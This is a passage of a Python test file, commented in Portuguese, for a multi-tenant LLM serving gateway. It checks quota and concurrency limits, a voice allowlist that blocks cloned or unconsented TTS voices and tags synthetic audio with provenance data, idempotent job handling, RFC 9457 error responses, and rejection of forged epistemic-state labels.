            assert overflow_body["error"] == "tenant_token_budget_exceeded"
            assert overflow_body["trace_level"] == "L2"
            assert overflow_body["policy_epoch"] == 4
            assert overflow_body["safety_plane_epoch"] == 5
            assert overflow_body["fail_closed"] is True
            assert overflow_resp.headers.get("x-arkhe-trace-level") == "L2"

            # 3b) Isolamento Patchwork: outro tenant legítimo continua operando normalmente (HTTP 200)
            ok_other = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-legitimo",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Qual hash?",
                    "max_tokens": 16,
                    "evidence": [{"id": "ev-1", "text": "O sistema usa BLAKE3."}],
                },
            )
            assert ok_other.status_code == 200
            assert _parse_sse_events(ok_other.text)[-1]["event"] == StreamEventType.DONE.value

            # 3c) Saturação de concorrência SSE por tenant (max_concurrent_streams_per_tenant=1)
            async def _open_slow_stream() -> httpx.Response:
                return await client.post(
                    "/v1/serving/stream",
                    json={
                        "tenant_id": "tenant-dos",
                        "model": "qwen2.5",
                        "backend": "vllm",
                        "prompt": "slow-stream",
                        "max_tokens": 16,
                        "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                    },
                )

            slow_task = asyncio.create_task(_open_slow_stream())
            await asyncio.wait_for(stream_started.wait(), timeout=2.0)

            second_concurrent = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-dos",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "segunda conexao simultanea",
                    "max_tokens": 10,
                    "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                },
            )
            assert second_concurrent.status_code == 429
            assert second_concurrent.json()["error"] == "tenant_concurrency_limit_exceeded"

            release_stream.set()
            first_resp = await asyncio.wait_for(slow_task, timeout=2.0)
            assert first_resp.status_code == 200

            # 3d) Saturação de jobs assíncronos por tenant (max_async_jobs_per_tenant=1)
            job1 = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "tenant-jobs-dos",
                        "model": "qwen2.5",
                        "prompt": "Job 1",
                        "max_tokens": 10,
                        "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                    }
                },
            )
            assert job1.status_code == 202

            job2 = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "tenant-jobs-dos",
                        "model": "qwen2.5",
                        "prompt": "Job 2 simultaneo",
                        "max_tokens": 10,
                        "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                    }
                },
            )
            assert job2.status_code == 429
            assert job2.json()["error"] == "tenant_async_job_limit_exceeded"

            # 3e) Endpoint Prometheus /metrics expõe contadores SOC obrigatórios
            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            metrics_text = metrics_resp.text
            assert METRIC_GATEWAY_TENANT_TOKENS_TOTAL in metrics_text
            assert METRIC_GATEWAY_QUOTA_REJECTIONS_TOTAL in metrics_text
            assert 'tenant_id="tenant-harvester"' in metrics_text
            assert 'tenant_id="tenant-legitimo"' in metrics_text

        await mock_client.aclose()

    asyncio.run(_run())


def test_voice_tts_rejects_unapproved_voice_deepfake_and_tags_synthetic_provenance() -> None:
    """Critério falsificável (Ring 0-6 v7): bloqueia voz/consent_scope não aprovados e carimba R0 + C4/C2PA."""
    piper_calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal piper_calls
        if request.url.path == "/v1/audio/transcriptions":
            return httpx.Response(200, json={"text": request.content.decode("utf-8")})
        if request.url.path == "/v1/chat/completions":
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["Áudio ", "verificado."]),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/audio/speech":
            piper_calls += 1
            body = json.loads(request.content.decode("utf-8"))
            return httpx.Response(200, content=f"pcm:{body['voice']}:{body['input']}".encode())
        return httpx.Response(404)

    policy = TtsVoicePolicy(
        policy_epoch=3,
        safety_plane_epoch=7,
        allowed_tts_voices=("pt_BR-faber-medium",),
        allowed_consent_scopes=("tts.synthetic.approved_voice",),
    )
    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            whisper_base_url="http://whisper.local",
            piper_base_url="http://piper.local",
            api_bearer_token="segredo-anti-deepfake",
            tts_voice_policy=policy,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
    )
    headers = {"Authorization": "Bearer segredo-anti-deepfake"}

    with TestClient(app) as client:
        # 1) Voz fora da allowlist GOV1 (tentativa de deepfake/clonagem) -> veto G3 fail-closed 403 + L5.
        with client.websocket_connect("/v1/serving/voice/ws", headers=headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-deepfake",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                    "voice": "ceo-cloned-deepfake",
                    "consent_scope": "tts.synthetic.approved_voice",
                }
            )
            err_voice = ws.receive_json()
            assert err_voice["event"] == VoiceEventType.ERROR.value
            assert err_voice["error_code"] == "tts_voice_not_allowed"
            assert err_voice["http_status"] == 403
            assert err_voice["containment_level"] == ContainmentLevel.L5.value
            assert err_voice["fail_closed"] is True
        assert piper_calls == 0

        # 2) Voz aprovada, mas consent_scope inválido -> veto G3 SafetyPlane 403 + L5.
        with client.websocket_connect("/v1/serving/voice/ws", headers=headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-deepfake",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                    "voice": "pt_BR-faber-medium",
                    "consent_scope": "voice_impersonation_no_consent",
                }
            )
            err_scope = ws.receive_json()
            assert err_scope["event"] == VoiceEventType.ERROR.value
            assert err_scope["error_code"] == "tts_consent_scope_vetoed"
            assert err_scope["http_status"] == 403
            assert err_scope["containment_level"] == ContainmentLevel.L5.value
            assert err_scope["fail_closed"] is True
        assert piper_calls == 0

        # 3) Downgrade escalonado L5 -> L2 -> L1 -> L0 (não pula L1 e bloqueia sem verificação limpa).
        gate: TtsAntiDeepfakeGate = app.state.tts_gate
        assert gate.containment_level is ContainmentLevel.L5
        with pytest.raises(TtsAntiDeepfakeRejectedError) as exc_dirty:
            gate.downgrade_containment(clean_verification=False)
        assert exc_dirty.value.error_code == "containment_downgrade_blocked"
        assert gate.downgrade_containment(clean_verification=True) is ContainmentLevel.L2
        assert gate.downgrade_containment(clean_verification=True) is ContainmentLevel.L1
        assert gate.downgrade_containment(clean_verification=True) is ContainmentLevel.L0

        # 4) Síntese legítima com voz GOV1 + consent_scope G3 -> R0 (G1-G6, G3 independente, dual-epoch, FS consumed) + C4/C2PA.
        with client.websocket_connect("/v1/serving/voice/ws", headers=headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ok",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                    "voice": "pt_BR-faber-medium",
                    "consent_scope": "tts.synthetic.approved_voice",
                }
            )
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-c2pa-1",
                    "audio_b64": base64.b64encode(b"confirmar proveniencia").decode("ascii"),
                    "end_of_turn": True,
                }
            )
            events: list[dict[str, Any]] = []
            while True:
                evt = ws.receive_json()
                events.append(evt)
                if evt["event"] == VoiceEventType.TURN_COMPLETED.value:
                    break

            tts_events = [e for e in events if e["event"] == VoiceEventType.TTS_AUDIO_CHUNK.value]
            assert len(tts_events) == 2
            assert piper_calls == 2

            for chunk_evt in tts_events:
                raw_pcm = base64.b64decode(chunk_evt["audio_b64"])
                prov = SyntheticProvenanceTag.model_validate_json(
                    json.dumps(chunk_evt["synthetic_provenance"])
                )
                assert prov.ring_stage == "C4"
                assert prov.standard == "C2PA-v2.1"
                assert prov.synthetic_audio is True
                assert prov.voice_id == "pt_BR-faber-medium"
                assert prov.consent_scope == "tts.synthetic.approved_voice"
                assert prov.audio_sha256 == hashlib.sha256(raw_pcm).hexdigest()

                receipt = ReceiptEpochHeader.model_validate_json(
                    json.dumps(chunk_evt["receipt_header"])
                )
                assert receipt.candidate_act_stage == "G0"
                assert receipt.policy_epoch == 3
                assert receipt.safety_plane_epoch == 7
                assert set(receipt.gate_signatures.keys()) == {"G1", "G2", "G3", "G4", "G5", "G6"}
                assert receipt.g3_independent_signature == receipt.gate_signatures["G3"]
                assert receipt.h5_fs_state is ExecutionState.CONSUMED
                assert receipt.canonical_recovery_route == "L4 -> RING 6 (R1-R7)"
                assert receipt.fs_commit_targets == ("R6", "H5", "L5", "V1")
                assert receipt.gov2_tripwire_targets == ("TW4", "TW5")
                assert prov.receipt_id == receipt.receipt_id

            completed = events[-1]
            assert completed["synthetic_provenance"]["standard"] == "C2PA-v2.1"
            assert completed["receipt_header"]["h5_fs_state"] == ExecutionState.CONSUMED.value

            # Anti-replay H5 <-> FS: tentar reutilizar recibo já consumido falha fechado.
            consumed_receipt = ReceiptEpochHeader.model_validate_json(
                json.dumps(completed["receipt_header"])
            )
            with pytest.raises(TtsAntiDeepfakeRejectedError) as exc_replay:
                gate.verify_and_consume_fs(
                    consumed_receipt,
                    voice="pt_BR-faber-medium",
                    language="pt-BR",
                    consent_scope="tts.synthetic.approved_voice",
                    tenant_id="tenant-ok",
                    turn_id="turn-c2pa-1",
                )
            assert exc_replay.value.error_code == "tts_receipt_replay_or_unknown"

    # 5) Uso direto de PiperStreamingTtsAdapter também bloqueia voz não aprovada (sem aceitação irrestrita).
    async def _direct_adapter_checks() -> None:
        direct_adapter = PiperStreamingTtsAdapter(
            synthesize_fn=lambda text, voice, lang: f"{voice}:{text}".encode(),
            voice_policy=policy,
        )

        async def _one_delta() -> AsyncIterator[str]:
            yield "Olá"

        with pytest.raises(TtsAntiDeepfakeRejectedError) as exc_direct:
            async for _ in direct_adapter.stream_synthesize(
                _one_delta(),
                voice="unapproved-clone",
                language="pt-BR",
            ):
                pass
        assert exc_direct.value.error_code == "tts_voice_not_allowed"

        # 6) Promoção GOV4 exige V0 -> H5 verificado e epoch monotônico.
        next_policy = policy.model_copy(
            update={
                "policy_epoch": 4,
                "allowed_tts_voices": ("pt_BR-faber-medium", "pt_BR-edresson-low"),
            }
        )
        direct_gate = TtsAntiDeepfakeGate(policy)
        with pytest.raises(TtsAntiDeepfakeRejectedError) as exc_v0:
            direct_gate.promote_policy(next_policy, v0_anchor_verified=False)
        assert exc_v0.value.error_code == "v0_anchor_unverified"
        direct_gate.promote_policy(next_policy, v0_anchor_verified=True)
        assert direct_gate.policy.policy_epoch == 4
        assert any(e["event"] == "gov4_policy_promoted" for e in direct_gate.v1_audit_log)

    asyncio.run(_direct_adapter_checks())
    asyncio.run(mock_client.aclose())


def _assert_rfc9457_problem(
    response: httpx.Response,
    *,
    expected_status: int,
    expected_code: str | None = None,
) -> dict[str, Any]:
    """Valida que uma resposta de erro segue RFC 9457 (`application/problem+json`)."""
    assert response.status_code == expected_status, (
        f"Esperado HTTP {expected_status}, obtido {response.status_code}: {response.text}"
    )
    content_type = response.headers.get("content-type", "")
    assert content_type.startswith(PROBLEM_JSON_CONTENT_TYPE), (
        f"Esperado Content-Type {PROBLEM_JSON_CONTENT_TYPE}, obtido {content_type!r}"
    )
    body = response.json()
    problem = ProblemDetails.model_validate(body)
    assert problem.status == expected_status
    assert problem.type.startswith("urn:arkhe:problem:")
    assert problem.title
    assert problem.detail
    assert problem.code
    assert problem.error == problem.code
    assert problem.fail_closed is True
    if expected_code is not None:
        assert problem.code == expected_code
    return body


def test_jobs_idempotency_redis_and_memory_tenant_scoped_and_conflict_409() -> None:
    """Teste consumidor: idempotência por (tenant_id, key) + SHA-256 + header Idempotency-Key + 409 RFC 9457."""

    class FakeIdempotentRedis:
        def __init__(self) -> None:
            self.store: dict[str, str] = {}
            self.ttls: dict[str, int | None] = {}
            self.lists: dict[str, list[str]] = {}

        async def set(
            self,
            key: str,
            value: str,
            ex: int | None = None,
            nx: bool = False,
        ) -> bool | None:
            if nx and key in self.store:
                return None
            self.store[key] = value
            self.ttls[key] = ex
            return True

        async def get(self, key: str) -> str | None:
            return self.store.get(key)

        async def delete(self, key: str) -> int:
            return 1 if self.store.pop(key, None) is not None else 0

        async def rpush(self, queue_name: str, value: str) -> None:
            self.lists.setdefault(queue_name, []).append(value)

        async def ping(self) -> bool:
            return True

    def _job_payload(tenant_id: str, prompt: str, *, body_key: str | None = None) -> dict[str, Any]:
        payload: dict[str, Any] = {
            "queue_name": "arkhe.serving.idem",
            "priority": 5,
            "request": {
                "tenant_id": tenant_id,
                "model": "qwen2.5",
                "backend": "vllm",
                "prompt": prompt,
                "evidence": [{"id": "ev-1", "text": "O protocolo usa BLAKE3."}],
            },
        }
        if body_key is not None:
            payload["idempotency_key"] = body_key
        return payload

    async def _exercise_queue(
        queue: Any,
        *,
        fake_redis: FakeIdempotentRedis | None = None,
        dispatched: list[tuple[str, dict[str, Any]]] | None = None,
    ) -> None:
        mock_client = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))
            )
        )
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
                rate_limit_requests=100,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=queue,
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            # 1) Primeiro envio com header Idempotency-Key cria o job.
            r1 = await client.post(
                "/v1/serving/jobs",
                headers={"Idempotency-Key": "idem-shared-key"},
                json=_job_payload("tenant-alpha", "Resumo A"),
            )
            assert r1.status_code == 202
            job_id_alpha = r1.json()["job_id"]

            # 2) Replay idêntico (mesmo tenant + mesma chave + mesmo payload, inclusive no corpo) retorna o mesmo job_id.
            r2 = await client.post(
                "/v1/serving/jobs",
                headers={"Idempotency-Key": "idem-shared-key"},
                json=_job_payload("tenant-alpha", "Resumo A", body_key="idem-shared-key"),
            )
            assert r2.status_code == 202
            assert r2.json()["job_id"] == job_id_alpha

            # 3) Outro tenant com a MESMA chave não colide e recebe um job_id distinto.
            r_other_tenant = await client.post(
                "/v1/serving/jobs",
                headers={"Idempotency-Key": "idem-shared-key"},
                json=_job_payload("tenant-beta", "Resumo A"),
            )
            assert r_other_tenant.status_code == 202
            job_id_beta = r_other_tenant.json()["job_id"]
            assert job_id_beta != job_id_alpha

            # 4) Mesmo tenant + mesma chave + payload divergente -> 409 Conflict em application/problem+json.
            r_conflict = await client.post(
                "/v1/serving/jobs",
                headers={"Idempotency-Key": "idem-shared-key"},
                json=_job_payload("tenant-alpha", "Resumo DIVERGENTE"),
            )
            _assert_rfc9457_problem(
                r_conflict,
                expected_status=409,
                expected_code="idempotency_conflict",
            )

            # 5) Header Idempotency-Key divergente de idempotency_key no body -> 409 Conflict RFC 9457.
            r_header_body_conflict = await client.post(
                "/v1/serving/jobs",
                headers={"Idempotency-Key": "idem-header-1"},
                json=_job_payload("tenant-alpha", "Resumo A", body_key="idem-body-2"),
            )
            _assert_rfc9457_problem(
                r_header_body_conflict,
                expected_status=409,
                expected_code="idempotency_conflict",
            )

            if fake_redis is not None:
                alpha_idem_key = "arkhe:serving:job:idem:tenant-alpha:idem-shared-key"
                beta_idem_key = "arkhe:serving:job:idem:tenant-beta:idem-shared-key"
                assert alpha_idem_key in fake_redis.store
                assert beta_idem_key in fake_redis.store
                alpha_meta = json.loads(fake_redis.store[alpha_idem_key])
                assert alpha_meta["tenant_id"] == "tenant-alpha"
                assert alpha_meta["idempotency_key"] == "idem-shared-key"
                assert alpha_meta["job_id"] == job_id_alpha
                assert len(alpha_meta["payload_sha256"]) == 64
                assert fake_redis.ttls[alpha_idem_key] == 3600
                # Apenas 2 jobs enfileirados (alpha + beta), sem duplicar no replay nem no 409.
                assert len(fake_redis.lists.get("arkhe.serving.idem", [])) == 2
            if dispatched is not None:
                assert len(dispatched) == 2

        await mock_client.aclose()

    async def _run() -> None:
        mem_queue = InMemoryJobQueue()
        await _exercise_queue(mem_queue)

        fake_redis = FakeIdempotentRedis()
        dispatched: list[tuple[str, dict[str, Any]]] = []

        def fake_celery_send_task(name: str, **kwargs: Any) -> str:
            dispatched.append((name, kwargs))
            return f"celery-task-{len(dispatched)}"

        redis_queue = RedisJobQueue(
            "redis://127.0.0.1:6379/0",
            redis_client=fake_redis,
            celery_dispatcher=fake_celery_send_task,
        )
        await _exercise_queue(redis_queue, fake_redis=fake_redis, dispatched=dispatched)

        # Verifica diretamente que ambas as filas levantam IdempotencyConflictError em divergência.
        req_direct_1 = AsyncInferenceJobRequest(
            idempotency_key="direct-key",
            request=ServingStreamRequest(
                tenant_id="tenant-direct",
                model="qwen2.5",
                prompt="Payload original",
            ),
        )
        req_direct_2 = AsyncInferenceJobRequest(
            idempotency_key="direct-key",
            request=ServingStreamRequest(
                tenant_id="tenant-direct",
                model="qwen2.5",
                prompt="Payload alterado",
            ),
        )
        await mem_queue.enqueue(req_direct_1)
        with pytest.raises(IdempotencyConflictError) as exc_mem:
            await mem_queue.enqueue(req_direct_2)
        assert exc_mem.value.http_status == 409

        await redis_queue.enqueue(req_direct_1)
        with pytest.raises(IdempotencyConflictError) as exc_redis:
            await redis_queue.enqueue(req_direct_2)
        assert exc_redis.value.http_status == 409

    asyncio.run(_run())


def test_serving_gateway_errors_return_rfc9457_and_match_openapi_snapshot() -> None:
    """Teste consumidor: erros HTTP/validação em RFC 9457 e paridade exata com openapi.json versionado."""
    spec_path = Path(__file__).resolve().parents[1] / "openapi.json"
    assert spec_path.is_file(), f"Contrato OpenAPI versionado ausente em {spec_path}"

    async def _run() -> None:
        mock_client = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, content=_vllm_sse_bytes(["Resposta sem suporte."]))
            )
        )
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                api_bearer_token="secret-rfc9457-token",
                rate_limit_requests=3,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )

        # 1) Paridade exata entre app.openapi() e integrations/arkhe-python-runtime/openapi.json.
        expected_openapi = json.loads(spec_path.read_text(encoding="utf-8"))
        live_openapi = app.openapi()
        assert live_openapi == expected_openapi, (
            "Contrato OpenAPI versionado em integrations/arkhe-python-runtime/openapi.json "
            "diverge de app.openapi()."
        )
        assert "ProblemDetails" in live_openapi["components"]["schemas"]

        auth_headers = {"Authorization": "Bearer secret-rfc9457-token"}
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            # 2) 401 Unauthorized -> application/problem+json
            r_401 = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "t-rfc",
                        "model": "qwen2.5",
                        "prompt": "Oi",
                    }
                },
            )
            _assert_rfc9457_problem(r_401, expected_status=401, expected_code="unauthorized")

            # 3) 403 Forbidden (sem X-Tenant-Id) -> application/problem+json
            r_403 = await client.get("/v1/serving/jobs/job-inexistente", headers=auth_headers)
            _assert_rfc9457_problem(r_403, expected_status=403)

            # 4) 404 Not Found (job inexistente + rota inexistente) -> application/problem+json
            r_404_job = await client.get(
                "/v1/serving/jobs/job-inexistente",
                headers={**auth_headers, "X-Tenant-Id": "t-rfc"},
            )
            _assert_rfc9457_problem(r_404_job, expected_status=404)

            r_404_route = await client.get("/v1/serving/rota-desconhecida", headers=auth_headers)
            _assert_rfc9457_problem(r_404_route, expected_status=404)

            # 5) 422 RequestValidationError -> application/problem+json
            r_422 = await client.post(
                "/v1/serving/jobs",
                headers=auth_headers,
                json={"request": {"tenant_id": "t-rfc", "model": "qwen2.5"}},
            )
            _assert_rfc9457_problem(r_422, expected_status=422, expected_code="validation_error")

            # 6) 429 Rate Limit -> application/problem+json
            for _ in range(3):
                await client.get(
                    "/v1/serving/jobs/job-inexistente",
                    headers={**auth_headers, "X-Tenant-Id": "t-rate"},
                )
            r_429 = await client.get(
                "/v1/serving/jobs/job-inexistente",
                headers={**auth_headers, "X-Tenant-Id": "t-rate"},
            )
            _assert_rfc9457_problem(r_429, expected_status=429)

        # 7) 503 Service Unavailable (Redis indisponível) -> application/problem+json
        class _DownRedis:
            async def set(self, *args: Any, **kwargs: Any) -> Any:
                raise ConnectionError("redis down")

            async def get(self, *args: Any, **kwargs: Any) -> Any:
                raise ConnectionError("redis down")

            async def rpush(self, *args: Any, **kwargs: Any) -> Any:
                raise ConnectionError("redis down")

            async def ping(self) -> bool:
                raise ConnectionError("redis down")

        app_down_queue = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=RedisJobQueue("redis://127.0.0.1:6379/0", redis_client=_DownRedis()),
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_down_queue), base_url="http://gateway.test"
        ) as client_down:
            r_503_job = await client_down.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "t-503",
                        "model": "qwen2.5",
                        "prompt": "Oi",
                    }
                },
            )
            _assert_rfc9457_problem(
                r_503_job, expected_status=503, expected_code="redis_enqueue_failed"
            )
            r_503_health = await client_down.get("/healthz")
            _assert_rfc9457_problem(r_503_health, expected_status=503)

        await mock_client.aclose()

    asyncio.run(_run())


def test_serving_gateway_derives_epistemic_state_from_verified_citation_and_card_artifacts() -> (
    None
):
    """Teste consumidor AACA: deriva estado epistêmico exclusivamente de citações e digest verificados."""
    card_digest = "a" * 64
    evidence_payload = [
        {
            "id": "ev-aaca-1",
            "text": "Recibos AFiR utilizam assinatura ML-DSA-65 e hash BLAKE3 com verificação fail-closed.",
            "tenant_id": "tenant-aaca",
        }
    ]
    supported_answer = "Recibos AFiR utilizam assinatura ML-DSA-65 e hash BLAKE3."
    unsupported_answer = "Recibos AFiR utilizam assinatura RSA-2048 sem verificação."

    async def _run() -> None:
        # 1) Citação verificada SEM algorithm_card_digest -> EMPIRICALLY_VALIDATED
        mock_supported = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, content=_vllm_sse_bytes([supported_answer]))
            )
        )
        app_empirical = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            ),
            upstream_client=mock_supported,
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_empirical), base_url="http://gateway.test"
        ) as client:
            resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-aaca",
                    "model": "qwen2.5",
                    "prompt": "Qual assinatura os recibos AFiR utilizam?",
                    "evidence": evidence_payload,
                },
            )
            assert resp.status_code == 200
            events = _parse_sse_events(resp.text)
            verified_ev = next(e for e in events if e["event"] == "citation_verified")
            done_ev = next(e for e in events if e["event"] == "done")
            assert verified_ev["derived_epistemic_state"] == "EMPIRICALLY_VALIDATED"
            assert verified_ev.get("algorithm_card_digest") is None
            assert (
                verified_ev["citation_proof"]["derived_epistemic_state"] == "EMPIRICALLY_VALIDATED"
            )
            assert verified_ev["citation_proof"].get("algorithm_card_digest") is None
            assert done_ev["derived_epistemic_state"] == "EMPIRICALLY_VALIDATED"

            # Tentativa de auto-declarar rótulo epistêmico no payload HTTP -> 422 fail-closed.
            resp_forged = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-aaca",
                    "model": "qwen2.5",
                    "prompt": "Qual assinatura os recibos AFiR utilizam?",
                    "evidence": evidence_payload,
                    "derived_epistemic_state": "CALIBRATED_UNDER_SHIFT",
                },
            )
            assert resp_forged.status_code == 422

        # 2) Citação verificada COM algorithm_card_digest verificado -> CALIBRATED_UNDER_SHIFT
        app_calibrated = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                algorithm_card_digest=card_digest,
            ),
            upstream_client=mock_supported,
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_calibrated), base_url="http://gateway.test"
        ) as client:
            resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-aaca",
                    "model": "qwen2.5",
                    "prompt": "Qual assinatura os recibos AFiR utilizam?",
                    "evidence": evidence_payload,
                    "buffer_until_verified": True,
                },
            )
            assert resp.status_code == 200
            events = _parse_sse_events(resp.text)
            verified_ev = next(e for e in events if e["event"] == "citation_verified")
            done_ev = next(e for e in events if e["event"] == "done")
            assert verified_ev["derived_epistemic_state"] == "CALIBRATED_UNDER_SHIFT"
            assert verified_ev["algorithm_card_digest"] == card_digest
            assert (
                verified_ev["citation_proof"]["derived_epistemic_state"] == "CALIBRATED_UNDER_SHIFT"
            )
            assert verified_ev["citation_proof"]["algorithm_card_digest"] == card_digest
            assert done_ev["derived_epistemic_state"] == "CALIBRATED_UNDER_SHIFT"
            assert done_ev["algorithm_card_digest"] == card_digest

        # 3) Citação rejeitada -> UNVERIFIED e sem algorithm_card_digest
        mock_unsupported = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, content=_vllm_sse_bytes([unsupported_answer]))
            )
        )
        app_rejected = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                algorithm_card_digest=card_digest,
            ),
            upstream_client=mock_unsupported,
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_rejected), base_url="http://gateway.test"
        ) as client:
            resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-aaca",
                    "model": "qwen2.5",
                    "prompt": "Qual assinatura os recibos AFiR utilizam?",
                    "evidence": evidence_payload,
                },
            )
            assert resp.status_code == 200
            events = _parse_sse_events(resp.text)
            rejected_ev = next(e for e in events if e["event"] == "citation_rejected")
            assert rejected_ev["derived_epistemic_state"] == "UNVERIFIED"
            assert rejected_ev.get("algorithm_card_digest") is None
            assert rejected_ev.get("citation_proof") is None

        # 4) Contratos Pydantic rejeitam rótulos epistêmicos auto-declarados sem artefatos verificados.
        with pytest.raises(ValidationError):
            CitationProofContract(
                tenant_id="tenant-aaca",
                evidence_ids=["ev-aaca-1"],
                record_digest="b" * 64,
                verifier_backend=CitationGateMode.ARKHE_NATIVE,
                algorithm_card_digest=None,
                derived_epistemic_state="CALIBRATED_UNDER_SHIFT",
            )
        with pytest.raises(ValidationError):
            StreamEvent(
                event=StreamEventType.CITATION_REJECTED,
                sequence=1,
                error_code="unsupported_claim",
                detail="Rejeitado",
                http_status=422,
                derived_epistemic_state="EMPIRICALLY_VALIDATED",
            )

        # 5) ArkheAskCitationVerifier rejeita rótulo epistêmico auto-declarado pelo upstream.
        mock_forged_ask = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(
                    200,
                    json={
                        "citation_proof": {
                            "tenant_id": "tenant-aaca",
                            "evidence_ids": ["ev-aaca-1"],
                            "record_digest": "c" * 64,
                            "derived_epistemic_state": "CALIBRATED_UNDER_SHIFT",
                        }
                    },
                )
            )
        )
        ask_verifier = ArkheAskCitationVerifier(
            "http://arkhe-ask.local",
            client=mock_forged_ask,
        )
        with pytest.raises(UpstreamServingError) as exc_info:
            await ask_verifier.verify(
                tenant_id="tenant-aaca",
                query="Qual assinatura?",
                answer=supported_answer,
                evidence=[
                    EvidenceChunk(
                        id="ev-aaca-1",
                        text=evidence_payload[0]["text"],
                        tenant_id="tenant-aaca",
                    )
                ],
                claims=[],
            )
        assert exc_info.value.error_code == "self_declared_epistemic_state"

        await mock_supported.aclose()
        await mock_unsupported.aclose()
        await mock_forged_ask.aclose()

    asyncio.run(_run())


def test_gateway_job_and_tts_digests_enforce_nfc_jcs_and_reject_nan() -> None:
    """Valida disciplina UTF-8 -> NFC -> JCS e rejeição fail-closed de NaN/Inf nos 3 hashers do gateway."""
    from arkhe_serving_gateway.contracts import (
        AsyncInferenceJobRequest,
        ReceiptEpochHeader,
        ServingStreamRequest,
        TtsVoicePolicy,
    )
    from arkhe_serving_gateway.gateway import (
        TtsAntiDeepfakeGate,
        _compute_job_payload_sha256,
        _jcs_canonical_bytes,
    )

    nfc_text = "avalia\u00e7\u00e3o-caf\u00e9"
    nfd_text = "avaliac\u0327a\u0303o-cafe\u0301"
    assert nfc_text != nfd_text

    # 1) _compute_job_payload_sha256: equivalência NFC/NFD e rejeição fail-closed de NaN/Infinity.
    job_nfc = AsyncInferenceJobRequest(
        request=ServingStreamRequest(
            tenant_id=f"tenant-{nfc_text}",
            model="qwen2.5:7b",
            prompt=f"Explique {nfc_text}",
            temperature=0.5,
        ),
        idempotency_key="idem-nfc-1",
    )
    job_nfd = AsyncInferenceJobRequest(
        request=ServingStreamRequest(
            tenant_id=f"tenant-{nfd_text}",
            model="qwen2.5:7b",
            prompt=f"Explique {nfd_text}",
            temperature=0.5,
        ),
        idempotency_key="idem-nfd-2",
    )
    digest_job_nfc = _compute_job_payload_sha256(job_nfc)
    digest_job_nfd = _compute_job_payload_sha256(job_nfd)
    assert len(digest_job_nfc) == 64
    assert digest_job_nfc == digest_job_nfd

    for non_finite in (float("nan"), float("inf"), float("-inf")):
        bad_stream_req = ServingStreamRequest.model_construct(
            tenant_id="tenant-nan",
            model="qwen2.5:7b",
            prompt="teste",
